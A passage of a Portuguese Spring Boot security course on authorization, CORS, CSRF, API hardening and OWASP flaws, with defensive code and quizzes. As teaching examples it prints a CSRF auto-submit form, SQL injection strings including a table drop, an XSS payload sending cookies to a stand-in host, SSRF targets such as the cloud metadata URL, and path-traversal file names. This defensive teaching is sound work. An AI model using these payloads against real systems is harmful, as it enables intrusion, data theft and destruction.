        mvc.perform(post("/api/auth/cadastro").contentType(MediaType.APPLICATION_JSON)
                .content("""
                    {"email":"x@x.com","senha":"senha-de-teste-123","nome":"X","papeis":["ADMIN"]}"""))
           .andExpect(status().isBadRequest());
    }
}
```

:::mapa Mapa mental
Papel diz **o que** você pode fazer; posse diz **sobre qual registro**.
A defesa mais forte é a consulta: `findByIdAndClienteId` nem carrega o dado alheio.
404 em vez de 403 para dado de terceiros.
Identidade sempre do token, nunca de parâmetro.
DTO fechado contra mass assignment, e `@EnableMethodSecurity` sem falta.
Cada regra precisa de um teste que prova a negativa.
:::

```quiz
P: Qual é a correção mais robusta para BOLA?
+ Incluir o dono na consulta, para o registro de terceiros nem ser carregado
- Verificar o dono depois de carregar, com um `if`
- Usar UUID em vez de id sequencial
- Esconder o botão no front-end
> UUID dificulta adivinhar, mas não é autorização: quem souber o id ainda acessa.

P: Por que responder 404 em vez de 403 quando o recurso é de outro usuário?
+ Porque 403 confirma que o recurso existe, o que já é informação útil ao atacante
- Porque 403 é reservado para administradores
- Porque o Spring não permite 403 em `@PreAuthorize`
- Porque 404 é mais rápido
> A regra é não revelar nada sobre recursos aos quais a pessoa não tem acesso.

P: O que acontece se você usar `@PreAuthorize` sem `@EnableMethodSecurity`?
+ A anotação é ignorada silenciosamente, e o método fica desprotegido
- A aplicação não sobe
- O Spring registra um aviso no log
- A anotação funciona apenas em controllers
> É um dos erros mais perigosos justamente por não gerar sinal nenhum.

P: Por que `fail-on-unknown-properties: true` ajuda contra mass assignment?
+ Porque um campo inesperado no JSON passa a gerar erro, em vez de ser ignorado em silêncio
- Porque valida os tipos dos campos
- Porque impede requisições grandes
- Porque criptografa o corpo
> A defesa principal continua sendo o DTO fechado; isso é a rede de segurança.
```

---

## 13. CORS: o que é, o que não é

Quase todo desenvolvedor já perdeu uma tarde com CORS — em geral por acreditar que ele protege a API. Ele não protege.

### A Same-Origin Policy

:::definicao Origem
O trio **protocolo + domínio + porta**. `https://app.exemplo.com:443` é uma origem. Por padrão, o navegador impede que uma página de uma origem **leia** respostas de outra.
:::

| Origem da página | Origem da API | Mesma origem? |
| --- | --- | --- |
| `https://app.com` | `https://app.com/api` | Sim |
| `https://app.com` | `https://api.app.com` | **Não** (domínio) |
| `https://app.com` | `http://app.com` | **Não** (protocolo) |
| `http://localhost:3000` | `http://localhost:8080` | **Não** (porta) |

### CORS é um relaxamento, não uma proteção

```bash title="terminal — a prova"
curl -s http://localhost:8080/api/produtos        # funciona: curl ignora CORS por completo
```

:::erro "Configurei CORS, então só o meu front acessa a API"
Falso. CORS é aplicado **pelo navegador**, a partir de cabeçalhos que o servidor envia. Qualquer cliente que não seja navegador — `curl`, Postman, outro servidor, um script — ignora tudo. Quem protege a API é autenticação e autorização.
:::

### O preflight

:::fluxo Requisição não simples
Navegador | prepara a chamada
OPTIONS | pergunta antes
Servidor | responde o que permite
Navegador | compara
Requisição real | se permitido
:::

```bash title="terminal — simulando o preflight"
curl -i -X OPTIONS http://localhost:8080/api/pedidos \
  -H "Origin: https://app.loja.com" \
  -H "Access-Control-Request-Method: POST" \
  -H "Access-Control-Request-Headers: authorization,content-type"
```

```text title="resposta"
HTTP/1.1 200
Access-Control-Allow-Origin: https://app.loja.com
Access-Control-Allow-Methods: GET,POST,PUT,PATCH,DELETE,OPTIONS
Access-Control-Allow-Headers: authorization, content-type
Access-Control-Max-Age: 3600
Vary: Origin, Access-Control-Request-Method, Access-Control-Request-Headers
```

Requisições "simples" (GET e POST com tipos de conteúdo básicos) seguem direto. Qualquer coisa com `Authorization`, `Content-Type: application/json`, `PUT` ou `DELETE` dispara o preflight.

### Configuração central

```java title="src/main/java/br/com/loja/config/CorsConfig.java"
@Configuration
class CorsConfig {

    @Bean
    CorsConfigurationSource corsConfigurationSource(CorsProperties props) {
        var cfg = new CorsConfiguration();
        cfg.setAllowedOrigins(props.origens());                    // ① lista EXATA
        cfg.setAllowedMethods(List.of("GET","POST","PUT","PATCH","DELETE","OPTIONS"));
        cfg.setAllowedHeaders(List.of("Authorization","Content-Type","X-Correlation-Id"));
        cfg.setExposedHeaders(List.of("Location","X-Total-Count"));  // ② o JS só lê o que for exposto
        cfg.setAllowCredentials(props.credenciais());
        cfg.setMaxAge(Duration.ofHours(1));                          // ③ cacheia o preflight

        var source = new UrlBasedCorsConfigurationSource();
        source.registerCorsConfiguration("/api/**", cfg);
        return source;
    }
}
```

```java title="src/main/java/br/com/loja/config/CorsProperties.java"
@Validated
@ConfigurationProperties(prefix = "app.cors")
public record CorsProperties(@NotEmpty List<String> origens, boolean credenciais) {}
```

```yaml title="src/main/resources/application-dev.yml"
app:
  cors:
    origens: [ "http://localhost:3000", "http://localhost:5173" ]
    credenciais: false
```

```yaml title="src/main/resources/application-prod.yml"
app:
  cors:
    origens: [ "https://app.loja.com", "https://admin.loja.com" ]
    credenciais: true
```

```java title="src/main/java/br/com/loja/config/SecurityConfig.java"
http.cors(Customizer.withDefaults());    // precisa estar NA cadeia, para o preflight passar antes do auth
```

### O que não fazer

```java title="src/main/java/br/com/loja/exemplo/CorsErrado.java"
cfg.setAllowedOrigins(List.of("*"));
cfg.setAllowCredentials(true);                 // ❌ combinação proibida pelo próprio padrão

cfg.setAllowedOriginPatterns(List.of("*"));    // ❌ equivale a liberar tudo em API autenticada

// ❌ o pior: refletir a origem recebida
String origem = request.getHeader("Origin");
response.setHeader("Access-Control-Allow-Origin", origem);   // qualquer site passa a ter acesso
```

:::aviso CORS configurado em dois lugares
Se um gateway já trata CORS e o serviço também, a resposta sai com cabeçalhos duplicados — e o navegador rejeita. Escolha **um** lugar.
:::

### Diagnóstico rápido

| Sintoma | Causa provável |
| --- | --- |
| "No 'Access-Control-Allow-Origin' header" | Origem não está na lista |
| Erro só em POST/PUT, GET funciona | Preflight barrado: falta liberar método ou cabeçalho |
| Funciona no Postman, falha no navegador | É CORS mesmo (Postman não aplica) |
| Cookie não é enviado | Falta `allowCredentials` e `credentials: 'include'` no cliente |
| Cabeçalho não aparece no JS | Falta `exposedHeaders` |

:::mapa Mapa mental
Same-Origin Policy é a regra; CORS é a exceção que o servidor concede.
Aplicado pelo **navegador**: não protege a API de nenhum outro cliente.
Preflight `OPTIONS` precisa passar antes da autenticação.
Lista explícita de origens, por ambiente; nunca `*` com credenciais.
Um único lugar na arquitetura configura CORS.
:::

```quiz
P: CORS impede que um script acesse a sua API de fora do navegador?
+ Não: ele é aplicado pelo navegador, e qualquer outro cliente o ignora
- Sim, bloqueia qualquer origem não listada
- Sim, se `allowCredentials` for falso
- Apenas para requisições POST
> A proteção da API é autenticação e autorização; CORS trata de o que o navegador deixa a página **ler**.

P: Por que `allowedOrigins("*")` com `allowCredentials(true)` é rejeitado?
+ Porque enviar credenciais para qualquer origem anularia a proteção da Same-Origin Policy
- Porque o Spring não implementa essa combinação
- Porque `*` só vale para GET
- Porque exige HTTPS
> O próprio padrão proíbe; o Spring e os navegadores apenas o cumprem.

P: GET funciona e POST com JSON falha no navegador. O que investigar?
+ O preflight: provavelmente falta liberar o método ou o cabeçalho `Content-Type`
- O certificado HTTPS
- O token de autenticação
- O tamanho do corpo
> `Content-Type: application/json` basta para tornar a requisição "não simples".

P: Por que `exposedHeaders` existe?
+ Porque, por padrão, o JavaScript só enxerga um conjunto mínimo de cabeçalhos da resposta
- Para expor cabeçalhos ao servidor
- Para listar cabeçalhos aceitos na requisição
- Para evitar o preflight
> Sem ele, o `Location` de um 201 é invisível para o cliente.
```

---

## 14. CSRF e cookies

CSRF é o ataque que explora o fato de o navegador enviar cookies automaticamente. Entender **quando** ele se aplica evita tanto deixar a porta aberta quanto desabilitar proteção por engano.

### O ataque

```html title="site-malicioso.com — a vítima só precisa abrir esta página"
<h1>Você ganhou um prêmio!</h1>
<form id="f" action="https://banco.com/transferir" method="POST">
  <input type="hidden" name="para"  value="conta-do-atacante">
  <input type="hidden" name="valor" value="5000">
</form>
<script>document.getElementById('f').submit();</script>
```

```text title="o que acontece"
1. A vítima está logada em banco.com (cookie de sessão no navegador)
2. Abre site-malicioso.com
3. O navegador envia o POST para banco.com COM o cookie da vítima
4. banco.com vê uma requisição autenticada e executa a transferência
```

O atacante **não lê** a resposta — a Same-Origin Policy impede. Mas o efeito já aconteceu.

### Quando o CSRF se aplica

| Cenário | Precisa de proteção? |
| --- | --- |
| Sessão por **cookie** (app web tradicional, SPA com cookie) | **Sim** |
| API **stateless** com `Authorization: Bearer` | **Não**: o navegador não anexa o cabeçalho sozinho |
| JWT guardado em **cookie** | **Sim**: voltou a ser enviado automaticamente |

:::erro "Deu 403 no POST, então desabilitei o CSRF"
Se a aplicação usa cookie de sessão, isso abriu a porta para o ataque acima. `csrf.disable()` só é aceitável em API puramente Bearer.
:::

### As defesas

| Defesa | Como funciona |
| --- | --- |
| **Token CSRF** (padrão do Spring) | O servidor emite um token; o front o devolve em cabeçalho ou campo; o atacante não consegue lê-lo |
| **Cookie `SameSite`** | O navegador não envia o cookie em requisições originadas de outro site |
| Verificar `Origin`/`Referer` | Defesa complementar |
| Exigir cabeçalho customizado | Navegador só o permite via CORS com preflight |

### Token CSRF em SPA

```java title="src/main/java/br/com/loja/config/SecurityConfig.java"
@Bean
SecurityFilterChain comCookie(HttpSecurity http) throws Exception {
    http.csrf(csrf -> csrf
        .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse())   // JS lê XSRF-TOKEN
        .ignoringRequestMatchers("/api/webhooks/**"));                        // webhook assinado
    return http.build();
}
```

```javascript title="front/src/api.js"
function csrfToken() {
  return document.cookie.split('; ')
    .find(c => c.startsWith('XSRF-TOKEN='))
    ?.split('=')[1];
}

await fetch('/api/pedidos', {
  method: 'POST',
  credentials: 'include',
  headers: {
    'Content-Type': 'application/json',
    'X-XSRF-TOKEN': decodeURIComponent(csrfToken())
  },
  body: JSON.stringify(pedido)
});
```

:::nota Detalhes mudam entre versões
A integração do CSRF com SPAs tem particularidades por versão (proteção contra BREACH, `CsrfTokenRequestAttributeHandler`, necessidade de um filtro que force a geração do token). Siga a documentação da sua versão.
:::

### Cookies bem configurados

```java title="src/main/java/br/com/loja/auth/CookieFactory.java"
ResponseCookie sessao = ResponseCookie.from("SESSION", valor)
    .httpOnly(true)        // ① JavaScript não lê → mitiga roubo por XSS
    .secure(true)          // ② só por HTTPS
    .sameSite("Lax")       // ③ não enviado em POST vindo de outro site
    .path("/")
    .maxAge(Duration.ofHours(8))
    .build();
```

```yaml title="src/main/resources/application.yml"
server:
  servlet:
    session:
      cookie:
        http-only: true
        secure: true
        same-site: lax
```

| `SameSite` | Comportamento |
| --- | --- |
| `Strict` | Nunca enviado em requisição vinda de outro site (quebra links externos logados) |
| `Lax` | Enviado em navegação de topo por GET; bloqueado em POST de outro site |
| `None` | Sempre enviado — **exige** `Secure`; só com motivo claro |

### CORS × CSRF, lado a lado

| | CORS | CSRF |
| --- | --- | --- |
| O que é | Permissão para **ler** respostas entre origens | Ataque que **faz o navegador enviar** requisição autenticada |
| Quem aplica | **Navegador**, a partir de cabeçalhos do servidor | **Servidor**, validando token ou origem |
| Protege a API? | **Não** | **Sim**, no cenário de cookies |
| Erro típico | "blocked by CORS policy" no console | 403 em POST com cookie de sessão |

### Decidindo em 30 segundos

```text
A API usa Authorization: Bearer e não usa cookies?
   → CSRF pode ficar desabilitado. Configure CORS para o seu front.

A aplicação usa cookie de sessão (ou JWT em cookie)?
   → CSRF LIGADO + SameSite + HttpOnly + Secure.

O front está em outro domínio e usa cookies?
   → CORS com allowCredentials=true, origem exata, e CSRF ligado.
```

:::mapa Mapa mental
CSRF explora o envio automático de **cookies**; sem cookie, não há CSRF.
Token CSRF, `SameSite` e verificação de origem são defesas que se somam.
`HttpOnly` protege contra XSS; `SameSite` contra CSRF; `Secure` contra interceptação.
Desabilitar CSRF é uma decisão consciente, válida só em API Bearer.
:::

```quiz
P: Por que uma API que usa apenas `Authorization: Bearer` pode desabilitar o CSRF?
+ Porque o navegador não envia esse cabeçalho automaticamente em requisições de outros sites
- Porque tokens JWT são imunes a CSRF
- Porque a API é stateless
- Porque o CORS já protege
> O ataque CSRF depende de a credencial viajar sozinha — o que acontece com cookie, não com cabeçalho.

P: Guardar o JWT em cookie elimina qual risco e reintroduz qual?
+ Reduz o roubo por XSS (com `HttpOnly`) e reintroduz o risco de CSRF
- Elimina CSRF e reintroduz XSS
- Elimina os dois
- Não muda nada
> Por isso o cookie precisa de `SameSite` e, muitas vezes, de token CSRF junto.

P: O que `SameSite=Lax` permite?
+ O cookie segue em navegação de topo por GET, mas não em POST vindo de outro site
- O cookie nunca é enviado para outros sites
- O cookie é enviado em qualquer situação
- O cookie só vale para subdomínios
> `Strict` é mais rígido e quebra o caso de clicar em um link externo e já chegar logado.

P: Um POST com cookie de sessão retorna 403 e ninguém sabe por quê. Qual é a hipótese mais provável?
+ Falta o token CSRF na requisição
- O usuário não tem permissão
- O CORS está mal configurado
- O cookie expirou
> A resposta certa é fazer o front enviar o token, não desabilitar a proteção.
```

---

## 15. Endurecendo a API

Autenticação e autorização resolvem quem entra. Esta aula trata do resto: limitar abusos, fechar cabeçalhos, proteger segredos e deixar rastro.

### HTTPS e cabeçalhos

```java title="src/main/java/br/com/loja/config/SecurityConfig.java"
http.headers(h -> h
    .contentSecurityPolicy(csp -> csp.policyDirectives(
        "default-src 'none'; frame-ancestors 'none'; base-uri 'none'; form-action 'none'"))
    .httpStrictTransportSecurity(hsts -> hsts.includeSubDomains(true).maxAgeInSeconds(31536000))
    .referrerPolicy(r -> r.policy(ReferrerPolicyHeaderWriter.ReferrerPolicy.NO_REFERRER))
    .frameOptions(FrameOptionsConfig::deny)
    .permissionsPolicyHeader(p -> p.policy("geolocation=(), camera=(), microphone=()")));
```

```yaml title="src/main/resources/application.yml"
server:
  forward-headers-strategy: framework      # respeita X-Forwarded-* do proxy
```

```bash title="terminal — conferindo"
curl -sI https://api.loja.com/api/produtos | grep -iE 'strict|content-security|x-|referrer|permissions'
```

| Cabeçalho | Efeito |
| --- | --- |
| `Strict-Transport-Security` | O navegador passa a exigir HTTPS |
| `X-Content-Type-Options: nosniff` | Impede adivinhação do tipo de conteúdo |
| `X-Frame-Options: DENY` | Impede *clickjacking* |
| `Content-Security-Policy` | Restringe de onde scripts podem carregar |
| `Referrer-Policy` | Controla o que vaza no `Referer` |

:::dica Para API JSON, uma CSP restritiva é trivial
`default-src 'none'` não quebra nada, porque a resposta não carrega script nem estilo. Se a mesma aplicação serve HTML, a política exige mais cuidado.
:::

### Rate limit

```java title="src/main/java/br/com/loja/seguranca/RateLimitFilter.java"
@Component
public class RateLimitFilter extends OncePerRequestFilter {

    private static final int LIMITE = 5;
    private static final Duration JANELA = Duration.ofMinutes(1);

    private final StringRedisTemplate redis;

    public RateLimitFilter(StringRedisTemplate redis) { this.redis = redis; }

    @Override
    protected boolean shouldNotFilter(HttpServletRequest req) {
        return !(req.getRequestURI().startsWith("/api/auth/") && "POST".equals(req.getMethod()));
    }

    @Override
    protected void doFilterInternal(HttpServletRequest req, HttpServletResponse res, FilterChain chain)
            throws ServletException, IOException {

        long bucket = Instant.now().getEpochSecond() / JANELA.toSeconds();
        String chave = "rl:%s:%s:%d".formatted(req.getRequestURI(), ipDe(req), bucket);

        Long atual = redis.opsForValue().increment(chave);
        if (atual != null && atual == 1L) redis.expire(chave, JANELA);

        if (atual != null && atual > LIMITE) {
            res.setStatus(429);
            res.setHeader("Retry-After", String.valueOf(JANELA.toSeconds()));
            res.setHeader("X-RateLimit-Limit", String.valueOf(LIMITE));
            res.setHeader("X-RateLimit-Remaining", "0");
            res.setContentType(MediaType.APPLICATION_PROBLEM_JSON_VALUE);
            res.getWriter().write("""
                {"title":"Muitas tentativas","status":429,"detail":"Aguarde um minuto"}""");
            return;
        }
        chain.doFilter(req, res);
    }

    private String ipDe(HttpServletRequest req) {
        String xff = req.getHeader("X-Forwarded-For");
        return (xff != null && CONFIO_NO_PROXY) ? xff.split(",")[0].trim() : req.getRemoteAddr();
    }
}
```

```anotacao
13-15: aplica só nas rotas sensíveis. Rate limit global costuma atrapalhar clientes legítimos.
24-25: contador por janela de tempo no Redis — funciona com várias instâncias (Fase 5, aula 19).
33: Retry-After diz ao cliente quando tentar de novo; sem ele, ele volta imediatamente.
42-44: X-Forwarded-For é forjável. Só confie nele se VOCÊ controla o proxy que o escreve.
```

:::aviso Bloqueio permanente de conta vira arma
Se 5 erros de senha travam a conta para sempre, o atacante erra de propósito e tranca a vítima. Prefira atraso progressivo e bloqueio temporário.
:::

### Limites de tamanho

```yaml title="src/main/resources/application.yml"
server:
  tomcat:
    max-http-form-post-size: 1MB
    max-swallow-size: 2MB
    connection-timeout: 5s
spring:
  servlet.multipart:
    max-file-size: 5MB
    max-request-size: 10MB
  data.web.pageable:
    max-page-size: 100
```

### Erros que não vazam

```yaml title="src/main/resources/application.yml"
server:
  error:
    include-message: never
    include-stacktrace: never
    include-binding-errors: never
    include-exception: false
```

```java title="src/main/java/br/com/loja/erro/ApiExceptionHandler.java"
@ExceptionHandler(DataIntegrityViolationException.class)
ProblemDetail conflito(DataIntegrityViolationException ex) {
    log.warn("violação de integridade", ex);                 // detalhe no log
    return ProblemDetail.forStatusAndDetail(
        HttpStatus.CONFLICT, "Não foi possível concluir: registro duplicado ou em uso");
}
```

### Segredos

```yaml title="src/main/resources/application.yml"
spring:
  datasource:
    password: ${DB_PASSWORD}       # sem padrão: falha na subida se faltar
app:
  jwt:
    secret: ${JWT_SECRET}
management:
  endpoint:
    env.show-values: never
```

```yaml title=".github/workflows/seguranca.yml"
name: seguranca
on: [push, pull_request]
jobs:
  checagens:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with: { fetch-depth: 0 }
      - name: Varredura de segredos
        uses: gitleaks/gitleaks-action@v2
      - uses: actions/setup-java@v4
        with: { distribution: temurin, java-version: '25' }
      - name: Dependências vulneráveis
        run: ./mvnw -B org.owasp:dependency-check-maven:check
      - name: Testes
        run: ./mvnw -B verify
```

:::erro "Apaguei o segredo no commit seguinte"
O histórico do Git guarda tudo. Um segredo que foi commitado **precisa ser rotacionado**, não apenas removido.
:::

### Auditoria

```java title="src/main/java/br/com/loja/auditoria/AuditoriaService.java"
@Service
public class AuditoriaService {

    private static final Logger log = LoggerFactory.getLogger("AUDITORIA");
    private static final Set<String> PROIBIDOS =
        Set.of("senha", "token", "cartao", "cvv", "authorization");

    public void registrar(String acao, Long usuarioId, Map<String, Object> dados) {
        log.info("acao={} usuario={} correlation={} dados={}",
            acao, usuarioId, MDC.get("correlationId"), sanitizar(dados));
    }

    private Map<String, Object> sanitizar(Map<String, Object> dados) {
        return dados.entrySet().stream().collect(Collectors.toMap(
            Map.Entry::getKey,
            e -> PROIBIDOS.contains(e.getKey().toLowerCase())
                ? "***"
                : String.valueOf(e.getValue()).replaceAll("[\\r\\n]", "_")));   // evita log forging
    }
}
```

| Registre | Nunca registre |
| --- | --- |
| Login (sucesso e falha), logout | Senha, token, cookie, `Authorization` |
| Troca de senha, mudança de papel | Cartão, CVV, documento completo |
| Acesso negado (403) e 429 | Corpo inteiro de requisições sensíveis |
| Ações administrativas, com autor e alvo | Dados pessoais sem necessidade (LGPD) |

### Idempotência

```java title="src/main/java/br/com/loja/pagamento/PagamentoController.java"
@PostMapping("/api/pagamentos")
ResponseEntity<PagamentoDto> pagar(@RequestHeader("Idempotency-Key") @NotBlank String chave,
                                   @Valid @RequestBody PagamentoRequest req) {
    return idempotencia.executar(chave, () -> service.pagar(req));
}
```

### Checklist de produção

```text
[ ] HTTPS obrigatório, HSTS ligado
[ ] Cabeçalhos conferidos com curl -I
[ ] Rate limit em login, cadastro e recuperação de senha
[ ] Paginação com teto e limites de upload
[ ] Erros sem stack trace, com id de correlação
[ ] Segredos em cofre ou variável; secret scanning no CI
[ ] Actuator e Swagger protegidos ou desligados
[ ] Dependências atualizadas (Dependabot ou Renovate)
[ ] Usuário do banco sem privilégios administrativos
[ ] Contêiner sem root, imagem enxuta
[ ] Auditoria com quem, o quê, quando — e sem dado sensível
```

:::mapa Mapa mental
Endurecer é somar camadas: TLS, cabeçalhos, limites, rate limit, segredos, auditoria.
Cada camada é barata e nenhuma é suficiente sozinha.
Mensagem de erro é superfície de ataque: genérica fora, detalhada no log.
Segredo commitado é segredo vazado: rotacione.
:::

```quiz
P: Por que bloquear a conta permanentemente após N falhas de login é uma má ideia?
+ Porque o atacante pode errar de propósito e trancar a vítima para fora — a defesa vira ataque
- Porque consome muito banco de dados
- Porque o Spring não suporta
- Porque viola a LGPD
> Atraso progressivo e bloqueio temporário atrapalham a força bruta sem criar negação de serviço.

P: Qual é o risco de confiar cegamente em `X-Forwarded-For` para o rate limit?
+ O cliente pode forjar o cabeçalho e burlar o limite usando IPs falsos
- O cabeçalho não existe em HTTP/2
- Ele quebra o CORS
- Ele aumenta a latência
> Só confie nele quando o proxy que o escreve está sob o seu controle e sobrescreve o valor recebido.

P: Um segredo foi commitado e removido no commit seguinte. O que fazer?
+ Rotacionar o segredo: ele continua acessível no histórico do repositório
- Nada, o commit seguinte resolve
- Reescrever a mensagem do commit
- Marcar o repositório como privado
> Qualquer clone feito antes da remoção também contém o valor.

P: Por que sanitizar quebras de linha nos valores que vão para o log?
+ Para impedir *log forging*: entrada com `\n` permite forjar linhas de log falsas
- Para economizar espaço em disco
- Porque o Logback não aceita quebras de linha
- Para melhorar a legibilidade apenas
> Um atacante pode fabricar uma linha "login OK" para confundir a investigação.
```

---

## 16. OWASP: as falhas que mais aparecem

A OWASP mantém listas de riscos usadas como referência no mercado. Esta aula percorre as que mais aparecem em APIs Spring, com o código vulnerável e a correção.

:::nota Edições mudam
O **OWASP Top 10** (web) e o **OWASP API Security Top 10** são revisados periodicamente, e os nomes e números mudam entre edições. Use esta aula como catálogo de defeitos e confira a edição vigente em `owasp.org`.
:::

### 1. Injeção de SQL

```java title="src/main/java/br/com/loja/exemplo/SqlInjection.java"
// ❌ VULNERÁVEL: concatenação
String sql = "select * from produto where nome like '%" + termo + "%'";
jdbcTemplate.queryForList(sql);
```

```text title="entradas de ataque"
termo = ' union select senha_hash, email, null, null from usuario --
termo = '; drop table pedido; --
email = ' or '1'='1
```

```java title="src/main/java/br/com/loja/produto/ProdutoRepository.java"
// ✅ parâmetros: o banco nunca interpreta o valor como comando
jdbc.sql("select id, nome from produto where nome like :termo")
    .param("termo", "%" + termo + "%")
    .query(Produto.class).list();

@Query("select u from Usuario u where lower(u.email) = lower(:email)")
Optional<Usuario> buscar(@Param("email") String email);
```

```java title="src/main/java/br/com/loja/produto/Ordenacao.java"
// o que parâmetros NÃO resolvem: nome de coluna e direção
private static final Set<String> ORDENAVEIS = Set.of("nome", "preco", "criadoEm");

public static Sort segura(String campo, String direcao) {
    if (!ORDENAVEIS.contains(campo)) throw new EntradaInvalida("campo inválido");
    return Sort.by("desc".equalsIgnoreCase(direcao) ? Sort.Direction.DESC : Sort.Direction.ASC, campo);
}
```

### 2. XSS

```java title="src/main/java/br/com/loja/comentario/ComentarioService.java"
// se a API ACEITA HTML (editor de texto rico), sanitize na entrada
private static final PolicyFactory POLITICA = Sanitizers.FORMATTING
    .and(Sanitizers.LINKS)
    .and(Sanitizers.BLOCKS);

public String limpar(String htmlDoUsuario) { return POLITICA.sanitize(htmlDoUsuario); }
```

```text title="antes e depois"
Entrada: <p onclick="roubar()">Oi <script>fetch('//mal.com?c='+document.cookie)</script></p>
Saída:   <p>Oi </p>
```

Uma API JSON não executa script, mas o **front** que a consome executa. Defesas: escapar na saída (Thymeleaf e React já fazem), CSP restritiva, cookies `HttpOnly` e sanitização quando HTML for aceito.

### 3. SSRF

```java title="src/main/java/br/com/loja/arquivo/BuscadorDeImagem.java"
@Service
public class BuscadorDeImagem {

    private static final Set<String> HOSTS = Set.of("cdn.loja.com", "images.parceiro.com");

    public byte[] baixar(String urlInformada) {
        URI uri = URI.create(urlInformada);
        validar(uri);
        return RestClient.create().get().uri(uri).retrieve().body(byte[].class);
    }

    private void validar(URI uri) {
        if (!"https".equals(uri.getScheme())) throw new EntradaInvalida("apenas https");
        if (!HOSTS.contains(uri.getHost()))   throw new EntradaInvalida("host não permitido");
        try {
            for (InetAddress ip : InetAddress.getAllByName(uri.getHost())) {
                if (ip.isLoopbackAddress() || ip.isAnyLocalAddress()
                 || ip.isSiteLocalAddress() || ip.isLinkLocalAddress()) {
                    throw new EntradaInvalida("destino interno");
                }
            }
        } catch (UnknownHostException e) {
            throw new EntradaInvalida("host inválido");
        }
    }
}
```

```text title="alvos clássicos de SSRF"
http://169.254.169.254/latest/meta-data/     credenciais da nuvem
http://localhost:8080/actuator/env           configuração interna
http://10.0.0.5:5432/                        banco na rede privada
file:///etc/passwd                           arquivo local
```

Desative também redirecionamentos automáticos (ou revalide a cada salto) e aplique timeout.

### 4. Upload de arquivos

```java title="src/main/java/br/com/loja/arquivo/UploadController.java"
@PostMapping(value = "/api/arquivos", consumes = MediaType.MULTIPART_FORM_DATA_VALUE)
ArquivoDto enviar(@RequestPart MultipartFile arquivo) throws IOException {

    if (arquivo.isEmpty() || arquivo.getSize() > 5 * 1024 * 1024) {
        throw new EntradaInvalida("tamanho inválido");
    }

    String tipo = new Tika().detect(arquivo.getInputStream());          // ① conteúdo real
    if (!Set.of("image/png", "image/jpeg", "application/pdf").contains(tipo)) {
        throw new EntradaInvalida("tipo não permitido: " + tipo);
    }

    String nome = UUID.randomUUID() + extensaoDe(tipo);                 // ② nome gerado por você
    Path destino = pastaBase.resolve(nome).normalize();
    if (!destino.startsWith(pastaBase)) throw new SecurityException("caminho inválido");  // ③

    arquivo.transferTo(destino);
    return new ArquivoDto(nome, tipo, arquivo.getSize());
}
```

```text title="nomes maliciosos"
../../../../etc/cron.d/backdoor
..\..\windows\system32\drivers\etc\hosts
shell.jsp%00.png
```

### 5. Desserialização insegura

```java title="src/main/java/br/com/loja/config/JacksonSeguro.java"
// ❌ permite ao atacante escolher a classe instanciada
mapper.activateDefaultTyping(LaissezFaireSubTypeValidator.instance, DefaultTyping.NON_FINAL);
```

```java title="src/main/java/br/com/loja/pagamento/PagamentoRequest.java"
// ✅ tipos fechados e declarados
@JsonTypeInfo(use = JsonTypeInfo.Id.NAME, property = "tipo")
@JsonSubTypes({
    @JsonSubTypes.Type(value = PagamentoPixRequest.class,    name = "PIX"),
    @JsonSubTypes.Type(value = PagamentoCartaoRequest.class, name = "CARTAO")
})
public sealed interface PagamentoRequest permits PagamentoPixRequest, PagamentoCartaoRequest {}
```

Nunca use `ObjectInputStream` com dados vindos de fora.

### 6. Misconfiguração

| Problema | Correção |
| --- | --- |
| Console H2, Swagger, Actuator abertos | Desligar ou proteger; perfis por ambiente |
| `ddl-auto=update` em produção | Migrations; `validate` |
| Credenciais padrão (`admin/admin`) | Remover, forçar troca |
| Stack trace visível | `server.error.include-*=never` |
| Portas de banco expostas à internet | Rede privada, firewall |

### 7. Componentes vulneráveis

```bash title="terminal"
./mvnw org.owasp:dependency-check-maven:check     # relatório em target/
./mvnw versions:display-dependency-updates
trivy image loja:1.0                              # vulnerabilidades da imagem
```

```yaml title=".github/dependabot.yml"
version: 2
updates:
  - package-ecosystem: maven
    directory: "/"
    schedule: { interval: weekly }
  - package-ecosystem: docker
    directory: "/"
    schedule: { interval: weekly }
```

O caso **Log4Shell** (2021) deixou a lição: dependência é superfície de ataque, e atualizar é parte da segurança.

### Modelagem de ameaças com STRIDE

| Letra | Ameaça | Pergunta | No nosso login |
| --- | --- | --- | --- |
| **S** | *Spoofing* | Como alguém finge ser outro? | BCrypt, MFA, token assinado |
| **T** | *Tampering* | O que pode ser alterado? | Assinatura verificada, algoritmo fixo |
| **R** | *Repudiation* | Temos prova de quem fez? | Auditoria com autor e horário |
| **I** | *Information disclosure* | O que pode vazar? | Mensagens uniformes, erros sem detalhe |
| **D** | *Denial of service* | O que derruba? | Rate limit, timeouts, limites de tamanho |
| **E** | *Elevation of privilege* | Como ganhar mais poder? | DTO fechado, papel no servidor |

### Para praticar

```bash title="terminal — somente em ambiente seu"
docker run --rm -p 3000:3000 bkimminich/juice-shop      # OWASP Juice Shop
docker run --rm -p 8080:8080 webgoat/webgoat            # OWASP WebGoat (Java/Spring)
docker run --rm -t ghcr.io/zaproxy/zaproxy zap-baseline.py -t http://host.docker.internal:8080
```

:::aviso Só em ambientes seus
Testar sistemas de terceiros sem autorização é crime. Juice Shop e WebGoat existem justamente para dar um alvo legítimo.
:::

### Revisão final, em perguntas

```text
1. Toda rota que altera estado exige autenticação E autorização?
2. Todo acesso por id verifica o DONO, não só o papel?
3. Alguma consulta concatena string vinda do usuário?
4. Algum erro devolve stack trace, SQL ou nome de classe?
5. Existe limite de tentativas no login e nas rotas caras?
6. Todos os segredos estão fora do repositório?
7. As dependências foram atualizadas no último mês?
8. Existe teste automatizado que PROVA cada negativa (401, 403, 404)?
```

:::mapa Mapa mental
As listas da OWASP são **checklist de revisão**, não leitura única.
Injeção se resolve com parâmetros; o que não é parametrizável vira *allowlist*.
Entrada é hostil até prova em contrário: tipo real do arquivo, host permitido, tipo declarado na desserialização.
Dependência desatualizada é vulnerabilidade conhecida esperando ser usada.
STRIDE transforma "será que é seguro?" em seis perguntas respondíveis.
:::

```quiz
P: Parâmetros em consultas resolvem injeção de SQL em todos os casos?
+ Não: nome de coluna e direção de ordenação não são parametrizáveis e exigem *allowlist*
- Sim, sempre
- Só em consultas JPQL
- Só quando se usa `JdbcClient`
> `order by ` + entrada do usuário é um vetor clássico que o `PreparedStatement` não cobre.

P: Qual é a defesa principal contra SSRF?
+ Lista de hosts permitidos e bloqueio de endereços internos depois de resolver o DNS
- Validar apenas o esquema da URL
- Usar timeout curto
- Bloquear requisições POST
